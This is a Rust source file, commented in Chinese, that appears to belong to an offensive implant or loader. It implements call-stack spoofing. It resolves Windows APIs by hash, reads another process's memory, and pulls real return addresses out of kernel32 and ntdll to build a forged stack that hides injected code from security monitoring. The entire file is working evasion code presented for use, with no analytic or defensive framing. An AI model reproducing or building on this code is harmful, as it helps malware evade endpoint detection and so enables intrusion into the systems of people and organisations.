//! 堆栈欺骗：从合法模块里取真实的返回地址，铺进伪造栈

use std::ffi::c_void;

/// 收集最多两个「合法模块内部的返回地址」。
///
/// 取 `BaseThreadInitThunk` 和 `RtlUserThreadStart` 里的调用点返回地址：
/// 这些地址真实存在于 kernel32 / ntdll 的代码段，出现在调用栈上比出现一个
/// `jmp $` 自然得多。
///
/// 注意：这些帧只作为数据被 pop gadget 吃掉，不会被执行。
/// 这是简化实现，不等于完整的调用栈伪造。
pub fn frames(h_process: *mut c_void) -> Vec<u64> {
    let mut frames = Vec::new();

    if let Some(function) = crate::api::resolve(mh!("kernel32.dll"), fh!("BaseThreadInitThunk")) {
        if let Some(site) = call_return_site(h_process, function, 0x80) {
            frames.push(site as u64);
        }
    }
    if let Some(function) = crate::api::resolve(mh!("ntdll.dll"), fh!("RtlUserThreadStart")) {
        if let Some(site) = call_return_site(h_process, function, 0x100) {
            frames.push(site as u64);
        }
    }

    frames
}

/// 在函数头部找 `FF 15`（间接调用）或 `E8`（直接调用），返回其后地址
fn call_return_site(h_process: *mut c_void, address: usize, limit: usize) -> Option<usize> {
    let mut buffer = vec![0u8; limit];
    let mut got = 0usize;
    let ok = unsafe {
        crate::dynapi::read_process_memory()(
            h_process,
            address as *const c_void,
            buffer.as_mut_ptr() as *mut c_void,
            limit,
            &mut got,
        )
    };
    if ok == 0 || got < 6 {
        return None;
    }

    for i in 0..got.saturating_sub(5) {
        if buffer[i] == 0xFF && buffer[i + 1] == 0x15 {
            return Some(address + i + 6);
        }
    }
    for i in 0..got.saturating_sub(4) {
        if buffer[i] == 0xE8 {
            return Some(address + i + 5);
        }
    }
    None
}
